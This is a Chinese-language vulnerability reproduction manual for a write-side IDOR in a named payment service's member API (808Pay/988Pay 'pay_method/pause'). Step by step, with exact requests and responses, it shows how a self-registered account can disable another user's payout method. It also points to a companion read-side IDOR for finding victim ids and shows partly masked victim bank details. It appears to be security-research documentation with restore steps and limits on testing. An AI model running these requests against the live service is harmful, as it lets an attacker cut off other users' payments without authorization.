# 808Pay/988Pay 系 mms 会员端「收款方式状态切换」写侧越权 —— 复现手册

配套读侧条目：808pay-mms-pay_method-detail-idor-cross-user-bankcard（同模块 GET /pay_method/{id} 无归属校验，只读）。

## 目标形态
- 808Pay/988Pay 同系 mms-service 会员中心，Vue3 SPA，登录页 `/login?id=<64hex>&redirect=/scanToThird`
- API 前缀 `/api/v1/mms/front/**`；pay_method 模块：`count` / `page` / `{id}`（读）、`edit` / `pause`（写）
- 加密网关：`/svc` ECDH-HKDF + AES-256-GCM，服务器 JWK 从 `GET /key/v3/get` 取
- 链路：`https://<线路域>/<b64url(AES-GCM(path))>`，body 明文 JSON

## 加密信封（必带）
```
X-Key: <ECDH 公钥>
X-Sign: <签名>
X-Encrypt-Ver: 3
X-Encrypt-Timestamp: <ms>
X-Encrypt-Signature: <签名>
```
现成客户端：任务 36 工作区 `h.py`。

## 前置
1. 自注册 NORMAL 会员（未实名即可）：`POST /api/v1/auth/mms/register` → `POST /api/v1/auth/mms/login` 取 `access_token`。
2. 一个他人收款方式的 id（可由同模块读侧 IDOR 枚举得到，仅取少量、不批量遍历）。

## 复现步骤

### 步骤 0：归属基线（先证明该记录不属于本账号）
```
GET /api/v1/mms/front/pay_method/count      Authorization: Bearer <NORMAL token>
→ 200 {"code":0,"msg":"操作成功","data":0}

GET /api/v1/mms/front/pay_method/page       Authorization: Bearer <同一 token>
→ 200 {"code":0,"data":{"total":0,"list":[]}}
```

### 步骤 1：读回目标记录当前状态
```
GET /api/v1/mms/front/pay_method/2          Authorization: Bearer <同一 token>
→ 200 {"code":0,"data":{
    "name":"**威","bank":{"name":"中国银行"},
    "accountCode":"6217 **** **** **** ***","status":1}}
```

### 步骤 2：无归属校验地停用他人收款方式（核心）
```
PUT /api/v1/mms/front/pay_method/pause
Authorization: Bearer <同一 NORMAL token>
Content-Type: application/json

{"id":2,"status":3}
→ 200 {"code":0,"msg":"操作成功","data":null}
```

### 步骤 3：回读确认写已真实生效
```
GET /api/v1/mms/front/pay_method/2  → 200，status 变为 3（停用）
```

### 步骤 4：恢复原状（必做）
```
PUT /api/v1/mms/front/pay_method/pause   {"id":2,"status":1}
→ 200 {"code":0}；GET 回读 status=1
```

### 步骤 5：对照实验（坐实缺陷而非设计）
```
# 同族 edit 做了归属校验
PUT /api/v1/mms/front/pay_method/edit   {"id":10,"bankBranch":"111X"}
→ 500 {"code":14001,"msg":"禁止修改非本人收款码信息"}

# pause 传不存在 id → 按全局 id 查记录后更新
PUT /api/v1/mms/front/pay_method/pause  {"id":99999999,"status":3}
→ 500 {"code":14001,"msg":"支付方式不存在"}

# 匿名（无 Authorization）
→ 401 {"code":10004,"msg":"您未登录或登录已失效"}
```

## 结论判据
- count/page 为 0（本账号无记录）+ pause 对他人 id 返回 code:0 + 回读 status 真实变化
  → pause 只校验「已登录」不校验归属（写侧 IDOR / 横向访问控制）。
- 同族 edit 明确回「禁止修改非本人收款码信息」，pause 无此判断 → 缺失是缺陷而非设计。
- 不存在的 id 回「支付方式不存在」→ 服务端按全局 id 取记录后更新，无任何 memberId 过滤。

## 影响
任意自注册会员可遍历 id 把他人的收款方式在 启用(1) ↔ 停用(3) 间切换，阻断他人收款/交易通道（资金面可用性/完整性），且与读侧 IDOR 同属「按全局 id 取记录」缺陷。

## 纪律
验证只用少量 id 并立即恢复原状态；禁止对真实用户记录批量遍历/长期保持停用。